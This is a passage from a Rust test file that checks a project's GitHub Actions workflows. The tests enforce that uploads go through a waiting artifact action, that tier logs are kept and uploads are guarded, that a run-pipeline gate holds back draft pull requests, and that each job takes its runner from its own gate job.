        .and_then(|jobs| field(jobs, name))
        .unwrap_or_else(|| panic!("{} has no jobs.{name}", path.display()))
}

fn steps_of<'a, 't>(job: &'a Yaml<'t>, name: &str) -> &'a [Yaml<'t>] {
    field(job, "steps")
        .and_then(Yaml::as_sequence)
        .map(Vec::as_slice)
        .unwrap_or_else(|| panic!("jobs.{name} has no steps"))
}

fn run_of<'a>(step: &'a Yaml) -> &'a str {
    field(step, "run").and_then(Yaml::as_str).unwrap_or("")
}

/// A job's `needs:`, which GitHub accepts as one name or a list of them.
fn needs_of(job: &Yaml) -> Vec<String> {
    match field(job, "needs") {
        Some(needs) if needs.as_sequence().is_some() => needs
            .as_sequence()
            .into_iter()
            .flatten()
            .filter_map(|n| n.as_str().map(str::to_string))
            .collect(),
        Some(needs) => needs.as_str().map(str::to_string).into_iter().collect(),
        None => Vec::new(),
    }
}

/// The shared upload action that waits for the artifact service before
/// uploading (#680), up to its `@`. Every upload goes through it so a
/// brief refusal does not fail a job whose tests passed.
const CORE_UPLOAD_ARTIFACT: &str =
    "antimatter-studios/rust-fs-core/.github/actions/upload-artifact@";

/// The direct upload action that [CORE_UPLOAD_ARTIFACT] replaces. It gives
/// up at once on a refused connection, so a regression to a direct upload is
/// refused here.
const DIRECT_UPLOAD_ARTIFACT: &str = "actions/upload-artifact@";

/// Whether `step` keeps `artifact`: an upload goes through
/// [CORE_UPLOAD_ARTIFACT] and a download is a direct `actions/<action>`.
fn is_artifact_step(step: &Yaml, action: &str, artifact: &str) -> bool {
    let prefix = if action == "upload-artifact" {
        CORE_UPLOAD_ARTIFACT.to_string()
    } else {
        format!("actions/{action}@")
    };
    field(step, "uses")
        .and_then(Yaml::as_str)
        .is_some_and(|uses| uses.starts_with(&prefix))
        && field(step, "with")
            .and_then(|with| field(with, "name"))
            .and_then(Yaml::as_str)
            == Some(artifact)
}

/// The job's condition with the run-pipeline gate in front taken off: every
/// job but the decision and `ci-ok` carries it, so a draft's push skips the
/// job instead of allocating a runner. What is left is the condition the job
/// would have had without it, which is what these checks judge.
fn without_draft_guard(condition: &str) -> &str {
    if condition == RUN {
        return "";
    }
    // The combined form the workflows write: the guard first, then the
    // original condition in one parenthesized group, which
    // scripts/check-ready-ci-gate.sh strips back to that condition alone.
    let prefix = format!("({RUN}) && (");
    if let Some(rest) = condition
        .strip_prefix(prefix.as_str())
        .and_then(|rest| rest.strip_suffix(')'))
    {
        return rest;
    }
    condition
}

/// Every step of `job` carries no non-gating key, and neither does the
/// job: the structure below is only the gate if all of it runs and all
/// of its failures count. The one exception is the run-pipeline gate, which
/// is true on every event but a draft's without the label.
fn assert_unconditional(job: &Yaml, name: &str, workflow: &str) {
    let condition = field(job, "if").and_then(Yaml::as_str).unwrap_or("");
    assert!(
        gates(&keys_of(job), condition),
        "{workflow} jobs.{name} must not be conditional or allowed to fail, and it may \
         carry only the run-pipeline gate, not `if: {condition}`"
    );
    assert_steps_unconditional(job, name, workflow);
}

/// As `assert_unconditional`, but the job may carry the one condition
/// rust-fs-core's ci-gate accepts: `if: needs.changes.outputs.code ==
/// 'true'`, needing `changes`. It is skipped, with the jobs after it, for a
/// change to documentation alone, and for a push to main whose commit the
/// merge queue already passed (scripts/ci-code.sh), and ci-ok accepts that
/// skip only then. Any other condition, and `continue-on-error`, is still
/// refused.
fn assert_unconditional_or_skipped_for_documentation(job: &Yaml, name: &str, workflow: &str) {
    let keys = keys_of(job);
    assert!(
        !keys.iter().any(|k| k == "continue-on-error"),
        "{workflow} jobs.{name} must not be allowed to fail"
    );
    if let Some(condition) = field(job, "if") {
        let condition = without_draft_guard(condition.as_str().unwrap_or(""));
        assert!(
            matches!(
                condition,
                "needs.changes.outputs.code == 'true'"
                    | "needs.changes.outputs.profile == 'full' && needs.changes.outputs.code == 'true'"
            ),
            "{workflow} jobs.{name} may be skipped only for a change to documentation alone, \
             or for the documentation-only fixture/VM skip, and it carries \
             `if: {condition}`"
        );
        assert!(
            needs_of(job).iter().any(|n| n == "changes"),
            "{workflow} jobs.{name} is gated on the changes job, so it must need it"
        );
    }
    assert_steps_unconditional(job, name, workflow);
}

fn assert_steps_unconditional(job: &Yaml, name: &str, workflow: &str) {
    for (at, step) in steps_of(job, name).iter().enumerate() {
        let keys = keys_of(step);
        // A STEP THAT RUNS NO COMMAND CANNOT GATE, AND MAY BE
        // CONDITIONAL (#264).
        //
        // The rule is right about `run:` steps: a conditional command is
        // a command that may not run, and the gate is the commands. It
        // was wrong about the others. `actions/upload-artifact` has no
        // `run:` — it cannot pass, cannot mask a failure and cannot make
        // a red job green — and without `if: always()` GitHub skips it
        // whenever an earlier step failed, which is the only time it is
        // worth having. The blanket ban therefore made the quiet suite's
        // logs unkeepable on exactly the runs that need them.
        //
        // `continue-on-error:` is still refused everywhere: on a `uses:`
        // step it says an upload that failed does not matter, which is a
        // different claim and not one this workflow makes.
        let commands = !run_of(step).is_empty();
        // THE MEMORY REPORT IS THE ONE COMMAND THAT MUST RUN WHEN THE
        // OTHERS DID NOT (#855). It is not a test command and it gates
        // nothing: it reads the job's own peak after the tier it follows,
        // and a failed job is the reading worth having, which is why it
        // carries `if: always()`. The resource report (#700) is the same
        // kind of step, memory and disk read last under `!cancelled()`.
        // The rest of the `run:` steps keep the rule unchanged.
        let memory_report = run_of(step).contains("scripts/job-memory.sh report")
            || run_of(step).trim() == "bash scripts/report-peak-memory.sh";
        let offending: Vec<&str> = keys
            .iter()
            .map(String::as_str)
            .filter(|k| match *k {
                "if" => commands && !memory_report,
                "continue-on-error" => true,
                _ => false,
            })
            .collect();
        assert!(
            offending.is_empty(),
            "{workflow} jobs.{name} step {at} ({:?}) carries {offending:?}: a step that \
             runs a command must not be conditional or allowed to fail",
            field(step, "name")
                .and_then(Yaml::as_str)
                .unwrap_or(run_of(step))
        );
    }
}

/// Whether some step of `steps` runs `chore <task>`.
fn runs_chore(steps: &[Yaml], task: &str) -> bool {
    steps
        .iter()
        .any(|step| chore_invocations(run_of(step)).iter().any(|t| t == task))
}

/// Whether running `chore <task>` reaches `../rust-fs-core/scripts/tier.sh` -- the one
/// thing that writes `tmp/logs/<tier>.log` -- following `task:` items
/// and `"{{.CHORE_EXE}}" <task>` commands down. A task naming itself
/// does not loop.
fn chore_writes_a_tier_log(
    tasks: &std::collections::BTreeMap<String, ChoreTask>,
    task: &str,
    path: &mut Vec<String>,
) -> bool {
    if path.iter().any(|on_path| on_path == task) {
        return false;
    }
    let Some(body) = tasks.get(task) else {
        panic!(
            "`chore {task}` names no task in chores.yml. Its tasks: {:?}",
            tasks.keys().collect::<Vec<_>>()
        );
    };
    path.push(task.to_string());
    let writes = body.cmds.iter().any(|cmd| match cmd {
        ChoreCmd::Shell { command, .. } => {
            command.contains("../rust-fs-core/scripts/tier.sh")
                // `scripts/guest-smoke.sh` writes tmp/logs/guest-smoke.log
                // itself, in the shape a tier's log has.
                || command.contains("scripts/guest-smoke.sh")
                // A task re-entering chore spells it `"{{.CHORE_EXE}}"`.
                || chore_invocations(&command.replace("\"{{.CHORE_EXE}}\"", "chore"))
                    .iter()
                    .any(|next| chore_writes_a_tier_log(tasks, next, path))
        }
        ChoreCmd::Task { name, .. } => chore_writes_a_tier_log(tasks, name, path),
        ChoreCmd::Other => false,
    });
    path.pop();
    writes
}

/// Every `uses: actions/upload-artifact@...` step in `workflow`, naming the
/// job and step. A direct upload bypasses the wait for the artifact service
/// (#680), so these workflows should have none.
fn direct_upload_steps(workflow: &str) -> Vec<String> {
    let document = load_document(workflow, Path::new("workflow"));
    let mut found = Vec::new();
    let Some(jobs) = field(&document, "jobs").and_then(Yaml::as_mapping) else {
        return found;
    };
    for (name, job) in jobs.iter() {
        let Some(name) = name.as_str() else { continue };
        let Some(steps) = field(job, "steps").and_then(Yaml::as_sequence) else {
            continue;
        };
        for (at, step) in steps.iter().enumerate() {
            let direct = field(step, "uses")
                .and_then(Yaml::as_str)
                .is_some_and(|uses| {
                    uses.starts_with(DIRECT_UPLOAD_ARTIFACT) || uses == "actions/upload-artifact"
                });
            if direct {
                found.push(format!("jobs.{name} step {at}"));
            }
        }
    }
    found
}

/// Every job in `workflow` that runs a step writing `tmp/logs/<tier>.log`
/// must keep its logs through [CORE_UPLOAD_ARTIFACT] pointed at `tmp/logs`.
/// A job that runs a tier and keeps no logs throws away the detail on the
/// runner; a direct upload or a wrong path does not keep it either.
fn unkept_tier_logs(workflow: &str, chores: &str) -> Vec<String> {
    let tasks = parse_chores(chores);
    let document = load_document(workflow, Path::new("workflow"));
    let mut found = Vec::new();
    let Some(jobs) = field(&document, "jobs").and_then(Yaml::as_mapping) else {
        return found;
    };
    for (name, job) in jobs.iter() {
        let Some(name) = name.as_str() else { continue };
        let Some(steps) = field(job, "steps").and_then(Yaml::as_sequence) else {
            continue;
        };
        let runs_a_tier = steps.iter().any(|step| {
            let script = run_of(step);
            script.contains("../rust-fs-core/scripts/tier.sh")
                || chore_invocations(script)
                    .iter()
                    .any(|task| chore_writes_a_tier_log(&tasks, task, &mut Vec::new()))
        });
        if !runs_a_tier {
            continue;
        }
        let kept = steps.iter().any(|step| {
            let uploads = field(step, "uses")
                .and_then(Yaml::as_str)
                .is_some_and(|uses| uses.starts_with(CORE_UPLOAD_ARTIFACT));
            let logs_path = field(step, "with")
                .and_then(|with| field(with, "path"))
                .and_then(Yaml::as_str)
                .is_some_and(|path| {
                    path.split_whitespace().any(|p| {
                        let p = p.trim_end_matches('/');
                        p == "tmp/logs" || p.starts_with("tmp/logs/")
                    })
                });
            uploads && logs_path
        });
        if !kept {
            found.push(format!("jobs.{name}"));
        }
    }
    found
}

/// UPLOADS THAT REFUSE AN EMPTY PATH MUST WAIT FOR THE STEP THAT FILLS
/// IT (#306).
///
/// Every conditional upload through [CORE_UPLOAD_ARTIFACT] in `workflow`
/// with `if-no-files-found: error`, whose `if:` does not require an EARLIER
/// step of the same job -- one that writes a tier log, directly or
/// through a `chore` task in `chores` -- to have run:
/// `steps.<id>.outcome != 'skipped'` (or `.conclusion`).
///
/// `if: always()` alone uploads after a job that died in setup, the
/// sibling checkout, the fixture download or lint, before any tier
/// wrote `tmp/logs/*.log`. The upload then finds nothing and adds a
/// second red step that hides the first -- the real cause. An upload
/// with no `if:` runs only when every earlier step succeeded, so it
/// cannot reach that state and is not reported.
fn unguarded_log_uploads(workflow: &str, chores: &str) -> Vec<String> {
    let tasks = parse_chores(chores);
    let document = load_document(workflow, Path::new("workflow"));
    let mut found = Vec::new();
    let Some(jobs) = field(&document, "jobs").and_then(Yaml::as_mapping) else {
        return found;
    };
    for (name, job) in jobs.iter() {
        let Some(name) = name.as_str() else { continue };
        let Some(steps) = field(job, "steps").and_then(Yaml::as_sequence) else {
            continue;
        };
        for (at, step) in steps.iter().enumerate() {
            let is_upload = field(step, "uses")
                .and_then(Yaml::as_str)
                .is_some_and(|uses| uses.starts_with(CORE_UPLOAD_ARTIFACT));
            let refuses_empty = field(step, "with")
                .and_then(|with| field(with, "if-no-files-found"))
                .and_then(Yaml::as_str)
                == Some("error");
            let Some(condition) = field(step, "if").and_then(Yaml::as_str) else {
                continue;
            };
            if !is_upload || !refuses_empty {
                continue;
            }
            let condition: String = condition.split_whitespace().collect();
            let waits = steps[..at].iter().any(|earlier| {
                let Some(id) = field(earlier, "id").and_then(Yaml::as_str) else {
                    return false;
                };
                let script = run_of(earlier);
                let writes = script.contains("../rust-fs-core/scripts/tier.sh")
                    || chore_invocations(script)
                        .iter()
                        .any(|task| chore_writes_a_tier_log(&tasks, task, &mut Vec::new()));
                writes
                    && ["outcome", "conclusion"].iter().any(|result| {
                        condition.contains(&format!("steps.{id}.{result}!='skipped'"))
                    })
            });
            if !waits {
                found.push(format!(
                    "jobs.{name} step {at} ({}) uploads with `if-no-files-found: error` under \
                     `if: {}` without waiting for a tier step to have run",
                    field(step, "name")
                        .and_then(Yaml::as_str)
                        .unwrap_or("unnamed"),
                    field(step, "if").and_then(Yaml::as_str).unwrap_or("")
                ));
            }
        }
    }
    found
}

/// Every upload in the workflows goes through rust-fs-core's waiting action
/// (#680): a direct `actions/upload-artifact` is refused.
#[test]
fn every_upload_waits_for_the_artifact_service_through_core() {
    let mut offending = Vec::new();
    for workflow in ["ci.yml", "release.yml", "fuzz.yml"] {
        let path = workflow_path(workflow);
        let text = read_or_panic(&path);
        offending.extend(
            direct_upload_steps(&text)
                .into_iter()
                .map(|found| format!("{workflow}: {found}")),
        );
    }
    assert!(
        offending.is_empty(),
        "these steps upload through a direct actions/upload-artifact, which gives up at \
         once when the artifact service refuses a connection. Call \
         {CORE_UPLOAD_ARTIFACT}latest instead:\n{}",
        offending.join("\n")
    );
}

/// Every CI job that runs a tier keeps its logs through the waiting action.
#[test]
fn every_job_that_runs_a_tier_keeps_its_logs() {
    let chores = read_or_panic(&manifest_dir().join("chores.yml"));
    let path = workflow_path("ci.yml");
    let text = read_or_panic(&path);
    let missing = unkept_tier_logs(&text, &chores);
    assert!(
        missing.is_empty(),
        "these jobs run a tier and keep no tmp/logs through {CORE_UPLOAD_ARTIFACT}: {missing:?}"
    );
}

/// Every workflow's tier-log uploads wait for their tier (#306).
#[test]
fn a_log_upload_that_refuses_an_empty_path_waits_for_its_tier_to_run() {
    let chores = read_or_panic(&manifest_dir().join("chores.yml"));
    let mut offending = Vec::new();
    for workflow in ["ci.yml", "release.yml", "fuzz.yml"] {
        let path = workflow_path(workflow);
        let text = read_or_panic(&path);
        offending.extend(
            unguarded_log_uploads(&text, &chores)
                .into_iter()
                .map(|found| format!("{workflow}: {found}")),
        );
    }
    assert!(
        offending.is_empty(),
        "a job that fails before any tier runs has no tmp/logs/*.log, so these uploads add \
         a second red step that hides the real failure. Give the tier step an `id:` and \
         upload `if: always() && steps.<id>.outcome != 'skipped'`:\n{}",
        offending.join("\n")
    );
}

/// THE PULL-REQUEST GATE'S SHAPE, now that every job runs chore tasks.
///
/// - `fixtures` builds the kernel-made images ONCE, in the
///   fs-linux-test-harness VM under KVM, on an x86_64 runner, and uploads
///   them. They are disk images, the same for every architecture.
/// - `test` runs on BOTH native architectures -- aarch64 matters on its
///   own: `c_char` is unsigned there, and Apple Silicon hosts run on it
///   -- and downloads those images rather than building them, because
///   GitHub's arm64 runners have no KVM. So no step of it may start a VM.
/// - `unit` runs the tier that needs no tool and no fixture, which is
///   where the overflow handshake lives (the guard above).
/// - `ci-ok` is the one required check. It runs on every event, even after
///   failed jobs, fails for a draft whose pipeline did not run, and must
///   need EVERY other job: a job it does not wait on can fail, or be
///   skipped, under a green required check. The set is computed from the
///   parsed jobs, so adding a job and forgetting ci-ok fails here.
///
/// And the tasks those jobs run must still be what they say:
/// `chore test` is unit, the tool and fixture checks, the oracle tiers, every
/// other suite in release, and the script tests; `chore lint` is clippy with warnings
/// denied.
/// A pull request gets CI whatever it is based on (#132).
#[test]
fn ci_runs_on_a_pull_request_against_any_base() {
    let path = workflow_path("ci.yml");
    let text = read_or_panic(&path);
    let document = load_document(&text, &path);
    let filter = pull_request_branch_filter(&document);
    assert!(
        filter.is_empty(),
        "ci.yml runs on pull requests only against {filter:?}. A pull request based on \
         anything else — a stacked one, which this repository uses routinely — runs no \
         CI at all, and still collects its review-bot ticks, so it reads as verified."
    );
}

/// The condition `<name>-gate` must carry: its job's own. `ci-ok` is the
/// exception: it reports on every event, and asks the gate runner for a
/// runner only when the pipeline runs (a held-back draft's takes a hosted one).
fn gate_condition(name: &str, body: &Yaml) -> Option<String> {
    if name == "ci-ok" {
        return Some(format!("({RUN}) && always()"));
    }
    field(body, "if").and_then(Yaml::as_str).map(str::to_string)
}

/// A fork head runs the gate job on GitHub's hosted ubuntu-24.04, skips the
/// self-hosted pick and answers its class's hosted fallback; every other run
/// keeps asking the runner gate on antimatter-vps-gate.
const FORK_GATE_RUNS_ON: &str =
    "${{ github.event.pull_request.head.repo.fork && 'ubuntu-24.04' || 'antimatter-vps-gate' }}";
const FORK_PICK_IF: &str = "${{ !github.event.pull_request.head.repo.fork }}";

fn hosted_fallback(class: &str) -> &'static str {
    match class {
        "linux-x64" | "linux-x64-kvm" => "ubuntu-24.04",
        "linux-arm64" => "ubuntu-24.04-arm",
        "macos-arm64" => "macos-15",
        "windows-x64" => "windows-latest",
        "windows-arm64" => "windows-11-arm",
        other => panic!("no hosted fallback for class {other}"),
    }
}

#[test]
fn every_ci_job_takes_its_runner_from_its_own_gate_job() {
    let path = workflow_path("ci.yml");
    let text = read_or_panic(&path);
    let document = load_document(&text, &path);
    // The runner class each job asks the gate for. KVM jobs ask for the KVM
    // class, test-arm64 for arm64 and the Windows cli jobs for Windows; the
    // rest take any Linux x86_64.
    for (name, class) in [
        ("changes", "linux-x64"),
        ("unit", "linux-x64"),
        ("fixtures", "linux-x64-kvm"),
        ("test", "linux-x64-kvm"),
        ("test-arm64", "linux-arm64"),
        ("guest-smoke", "linux-x64-kvm"),
        ("wasm", "linux-x64"),
        ("semver", "linux-x64"),
        ("msrv", "linux-x64"),
        ("cli", "linux-x64"),
        ("cli-windows-x86_64", "windows-x64"),
        ("cli-windows-arm64", "windows-arm64"),
        ("provenance", "linux-x64"),
        ("ci-ok", "linux-x64"),
    ] {
        let gate_name = format!("{name}-gate");
        let gate = job(&document, &gate_name, &path);
        assert_eq!(
            field(gate, "runs-on").and_then(Yaml::as_str),
            Some(FORK_GATE_RUNS_ON),
            "jobs.{gate_name} must run on the gate runner for non-fork runs and route a fork head to GitHub-hosted ubuntu-24.04"
        );
        let steps = steps_of(gate, &gate_name);
        assert_eq!(steps.len(), 1, "jobs.{gate_name} has the one pick step");
        assert_eq!(field(&steps[0], "id").and_then(Yaml::as_str), Some("pick"));
        assert_eq!(
            condition_of(&steps[0]),
            FORK_PICK_IF,
            "jobs.{gate_name} must skip the self-hosted pick for a fork head"
        );
        assert_eq!(
            field(&steps[0], "run").and_then(Yaml::as_str),
            Some(format!("runner-gate pick {class}").as_str()),
            "jobs.{gate_name} must ask for the {class} class"
        );
        let fallback = hosted_fallback(class);
        assert_eq!(
            field(gate, "outputs")
                .and_then(|outputs| field(outputs, "runner"))
                .and_then(Yaml::as_str),
            Some(format!("${{{{ steps.pick.outputs.runner || '{fallback}' }}}}").as_str()),
            "jobs.{gate_name} must default its runner output to {fallback} when the pick is skipped"
        );
        let gated = job(&document, name, &path);
        assert!(
            needs_of(gated).contains(&gate_name),
            "jobs.{name} must need {gate_name}"
        );
        assert_eq!(
            field(gate, "if").and_then(Yaml::as_str),
            gate_condition(name, gated).as_deref(),
            "jobs.{gate_name} must carry the same condition as jobs.{name}"
        );
        let expected = if name == "ci-ok" {
            "${{ needs.ci-ok-gate.outputs.runner || 'ubuntu-latest' }}".to_string()
        } else {
            format!("${{{{ needs.{gate_name}.outputs.runner }}}}")
        };
        assert_eq!(
            field(gated, "runs-on").and_then(Yaml::as_str),
            Some(expected.as_str()),
            "jobs.{name} must take its runner from {gate_name}"
        );
    }
}

/// The run-pipeline gate (rust-fs-core#640, the owner's decision of
/// 2026-12-17): one job decides once whether a pull request's run does the
/// work, and every other job reads that answer.
///
/// A draft without the label `run-pipeline:true` runs nothing but that
/// decision and `ci-ok`, and `ci-ok` FAILS, naming why: a skipped required
/// check reads to GitHub as passing, so a draft's run that skipped `ci-ok`
/// made a ready pull request whose only run was a draft run read CLEAN
/// (go-networkfs#172). The label runs a draft's whole pipeline, so the red
/// commit a draft carries can be shown red before its fix. Every other event
/// -- a ready pull request, push, merge_group, workflow_dispatch -- runs
/// everything, as before.
///
/// GitHub's default `pull_request` types are opened, synchronize and
/// reopened; `ready_for_review` starts a draft turned ready,
/// `converted_to_draft` re-decides a ready one turned back, and `labeled` /
/// `unlabeled` re-decide when the label comes or goes. Every job that could
/// take a runner on its own -- one with no `needs:`, or one whose condition
/// overrides the implicit `success()` so a skipped dependency does not stop
/// it -- must need `run-pipeline` and be gated on its answer, except the
/// decision itself and the aggregate, which must run and must read it. A
/// workflow that runs only when a pull request closes takes no runner while
/// it is a draft, so it is left alone.
const RUN_PIPELINE: &str = "run-pipeline";
const RUN: &str = "needs.run-pipeline.outputs.run == 'true'";
const PIPELINE_LABEL: &str = "run-pipeline:true";
const DRAFT_SWITCH_EVENTS: &[&str] = &[
    "opened",
    "synchronize",
    "reopened",
    "ready_for_review",
    "converted_to_draft",
    "labeled",
    "unlabeled",
];

fn draft_switch_types(on: &Yaml) -> Option<Vec<String>> {
    let pr = match on {
        _ if on.as_str() == Some("pull_request") => return Some(Vec::new()),
        _ if on.as_sequence().is_some() => {
            let named = on
                .as_sequence()?
                .iter()
                .any(|t| t.as_str() == Some("pull_request"));
            return named.then(Vec::new);
        }
        _ => field(on, "pull_request")?,
    };
    Some(
        field(pr, "types")
            .and_then(Yaml::as_sequence)
            .map(|types| {
                types
                    .iter()
                    .filter_map(|t| t.as_str().map(str::to_string))
                    .collect()
            })
            .unwrap_or_default(),
    )
}

/// Every string anywhere under `node`.
fn all_strings(node: &Yaml, out: &mut Vec<String>) {
    if let Some(s) = node.as_str() {
        out.push(s.to_string());
    } else if let Some(m) = node.as_mapping() {
        for (k, v) in m.iter() {
            all_strings(k, out);
            all_strings(v, out);
        }
    } else if let Some(s) = node.as_sequence() {
        for v in s {
            all_strings(v, out);
        }
    }
}

/// Whether the run-pipeline job has a step with `id: decide` that runs a
/// script. What the script answers is graded by
/// `tests/scripts/test-run-pipeline-decides.sh`: a test here runs no shell
/// (tests/test_contract.rs).
fn has_decide_script(job: &Yaml) -> bool {
    field(job, "steps")
        .and_then(Yaml::as_sequence)
        .into_iter()
        .flatten()
        .filter(|s| field(s, "id").and_then(Yaml::as_str) == Some("decide"))
        .any(|s| field(s, "run").and_then(Yaml::as_str).is_some())
}

fn run_pipeline_failures(path: &Path, document: &Yaml) -> Vec<String> {
    let mut failures = Vec::new();
    let name = path.display();
    let Some(types) = field(document, "on").and_then(draft_switch_types) else {
        return failures;
    };
    if !types.is_empty() && types.iter().all(|t| t == "closed") {
        return failures;
    }
    for event in DRAFT_SWITCH_EVENTS {
        if !types.iter().any(|t| t == event) {
            failures.push(format!("{name}: missing pull_request.types entry {event}"));
        }
    }
    let Some(jobs) = field(document, "jobs").and_then(Yaml::as_mapping) else {
        return failures;
    };
    let Some(gate) = jobs
        .iter()
        .find(|(k, _)| k.as_str() == Some(RUN_PIPELINE))
        .map(|(_, v)| v)
    else {
        failures.push(format!(
            "{name}: no {RUN_PIPELINE} job decides whether the run does the work"
        ));
        return failures;
    };
    if field(gate, "if").is_some() || !needs_of(gate).is_empty() {
        failures.push(format!(
            "{name}: jobs.{RUN_PIPELINE} must run on every event, with no `if:` and no `needs:`"
        ));
    }
    let wired = field(gate, "outputs")
        .and_then(|o| field(o, "run"))
        .and_then(Yaml::as_str)
        .is_some_and(|v| v.contains("steps.decide.outputs.run"));
    if !wired {
        failures.push(format!(
            "{name}: jobs.{RUN_PIPELINE} must publish outputs.run from its `decide` step"
        ));
    }
    if !has_decide_script(gate) {
        failures.push(format!("{name}: jobs.{RUN_PIPELINE} has no `decide` step"));
    }
    let mut strings = Vec::new();
    if let Some(steps) = field(gate, "steps") {
        all_strings(steps, &mut strings);
    }
    if !strings
        .iter()
        .any(|s| s.contains(&format!("'{PIPELINE_LABEL}'")))
    {
        failures.push(format!(
            "{name}: jobs.{RUN_PIPELINE} does not read the label {PIPELINE_LABEL}"
        ));
    }
    for (job, body) in jobs.iter() {
        let job = job.as_str().unwrap_or("?");
        if job == RUN_PIPELINE {
            continue;
        }
        let needs = needs_of(body);
        let condition = field(body, "if").and_then(Yaml::as_str).unwrap_or_default();
        let compact: String = condition.split_whitespace().collect();
        // A skipped dependency stops a job unless its condition overrides
        // GitHub's implicit success() status check.
        let overrides_success = ["always()", "cancelled()", "failure()", "success()"]
            .iter()
            .any(|function| compact.contains(function));
        if !needs.is_empty() && !overrides_success {
            continue;
        }
        if job == "ci-ok" {
            let mut text = Vec::new();
            if let Some(steps) = field(body, "steps") {
                all_strings(steps, &mut text);
            }
            let reads = text
                .iter()
                .any(|s| s.contains("needs.run-pipeline.outputs.run"));
            if !needs.iter().any(|n| n == RUN_PIPELINE) || !reads {
                failures.push(format!(
                    "{name}: jobs.ci-ok must need {RUN_PIPELINE} and fail when it did not run \
                     the pipeline, so a draft's ci-ok is red, never skipped"
                ));
            }
            if compact.contains("github.event.pull_request.draft") {
                failures.push(format!(
                    "{name}: jobs.ci-ok is skipped on a draft; a skipped required check reads \
                     as passing"
                ));
            }
            continue;
        }
        let gated =
            condition.trim() == RUN || condition.trim().starts_with(&format!("({RUN}) && "));
        if !needs.iter().any(|n| n == RUN_PIPELINE) || !gated {
            failures.push(format!(
                "{name}: jobs.{job} must need {RUN_PIPELINE} and carry `if: {RUN}` \
                 (or `({RUN}) && ...`)"
            ));
        }
    }
    failures
}

#[test]
fn pull_request_workflows_run_only_what_run_pipeline_allows() {
    let mut failures = Vec::new();
    let mut entries: Vec<PathBuf> = std::fs::read_dir(workflow_path("ci.yml").parent().unwrap())
        .expect("read the workflow directory")
        .map(|entry| entry.expect("read a workflow entry").path())
        .filter(|path| {
            matches!(
                path.extension().and_then(|ext| ext.to_str()),
                Some("yml" | "yaml")
            )
        })
        .collect();
    entries.sort();
    let mut checked = 0;
    for path in entries {
        let text = read_or_panic(&path);
        let documents = Yaml::load_from_str(&text).expect("a workflow parses as YAML");
        let Some(document) = documents.first() else {
            continue;
        };
        if path.file_name().and_then(|n| n.to_str()) == Some("ci.yml") {
            checked += 1;
        }
        failures.extend(run_pipeline_failures(&path, document));
    }
    assert_eq!(
        checked, 1,
        "ci.yml was not found, so this test checked nothing"
    );
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

#[test]
fn the_run_pipeline_check_discriminates() {
    let good = r#"
on:
  pull_request:
    types: [opened, synchronize, reopened, ready_for_review, converted_to_draft, labeled, unlabeled]
jobs:
  run-pipeline:
    runs-on: x
    outputs:
      run: ${{ steps.decide.outputs.run }}
    steps:
      - id: decide
        env:
          EVENT: ${{ github.event_name }}
          DRAFT: ${{ github.event.pull_request.draft }}
          LABELLED: ${{ contains(github.event.pull_request.labels.*.name, 'run-pipeline:true') }}
        run: |
          run=true
          if [ "$EVENT" = pull_request ] && [ "$DRAFT" = true ] && [ "$LABELLED" != true ]; then
            run=false
          fi
          echo "run=$run" >> "$GITHUB_OUTPUT"
  test:
    needs: run-pipeline
    if: needs.run-pipeline.outputs.run == 'true'
    runs-on: x
  ci-ok:
    needs: [run-pipeline, test]
    if: always()
    runs-on: x
    steps:
      - env:
          RUN: ${{ needs.run-pipeline.outputs.run }}
        run: test "$RUN" = true
"#;
    let check = |yaml: &str| {
        let docs = Yaml::load_from_str(yaml).expect("parses");
        run_pipeline_failures(Path::new("w.yml"), &docs[0])
    };
    assert!(check(good).is_empty(), "{:?}", check(good));
    // The old draft switch: ci-ok skipped on a draft.
    let skipped = good.replace(
        "    if: always()\n",
        "    if: (github.event_name != 'pull_request' || !github.event.pull_request.draft) && always()\n",
    );
    assert!(!check(&skipped).is_empty());
    // A job that takes a runner without asking.
    let ungated = good.replace("    if: needs.run-pipeline.outputs.run == 'true'\n", "");
    let ungated = ungated.replace("    needs: run-pipeline\n", "");
    assert!(!check(&ungated).is_empty());
    // No decision at all, and one that never reads the label.
    let undecided = good.replace("      - id: decide\n", "      - id: other\n");
    assert!(!check(&undecided).is_empty());
    let unlabelled = good.replace("'run-pipeline:true'", "'other'");
    assert!(!check(&unlabelled).is_empty());
    // A missing trigger type.
    let no_label_events = good.replace(", labeled, unlabeled", "");
    assert!(!check(&no_label_events).is_empty());
    // ci-ok that never reads the decision.
    let blind = good.replace("          RUN: ${{ needs.run-pipeline.outputs.run }}\n", "");
    assert!(!check(&blind).is_empty());
}

/// What the decision answers is graded by a shell guard, in the `changes` job
/// so a wrong one is refused before any tier takes a runner. This holds the
/// guard in place, with a row for every event, and its two broken decisions.
#[test]
fn the_run_pipeline_answers_are_graded_before_any_tier() {
    let guard = "tests/scripts/test-run-pipeline-decides.sh";
    let path = workflow_path("ci.yml");
    let workflow = read_or_panic(&path);
    let document = load_document(&workflow, &path);
    let steps = steps_of(job(&document, "changes", &path), "changes");
    assert!(
        steps
            .iter()
            .any(|step| run_of(step).trim() == format!("bash {guard}")
                && field(step, "if").is_none()),
        "jobs.changes must run {guard} on every event"
    );
    let text = read_or_panic(&Path::new(env!("CARGO_MANIFEST_DIR")).join(guard));
    for row in [
        r#"("pull_request", "true", "false", "false")"#,
        r#"("pull_request", "true", "true", "true")"#,
        r#"("pull_request", "false", "false", "true")"#,
        r#"("push", "", "false", "true")"#,
        r#"("merge_group", "", "false", "true")"#,
        r#"("workflow_dispatch", "", "false", "true")"#,
        r#"("runs a draft without the label", "run=false", "run=true")"#,
        r#"("holds back a labelled draft", ' && [ "$LABELLED" != true ]', "")"#,
    ] {
        assert!(text.contains(row), "{guard} no longer grades {row}");
    }
}

/// The commits of rust-fs-core whose reusable workflows give every job its own
/// runner gate. A `uses:` job has no `runs-on`, so the called workflow must.
/// v0.6.0 (f89f64c0) for branch-reap, and v0.8.1 (2d0f1b1b)
/// for release-cli, read job by job: each job runs on the runner its `-gate`
/// job picked.
const GATED_CORE_WORKFLOWS: &[&str] = &[
    "f89f64c0732e5a1f92e273d9439f29ca76ab2d74",
    "2d0f1b1b0a67ff025324b086466d4a22cf758df5",
];

/// NO WORKFLOW NAMES A RUNNER. Every job has a `<job>-gate` job with the same
/// condition, which asks the runner gate where the job should run.
#[test]
fn every_workflow_job_takes_its_runner_from_its_own_gate_job() {
    let directory = workflow_path("ci.yml").parent().unwrap().to_path_buf();
    let mut gated_jobs = 0;
    for entry in std::fs::read_dir(directory).expect("read the workflow directory") {
        let path = entry.expect("read a workflow entry").path();
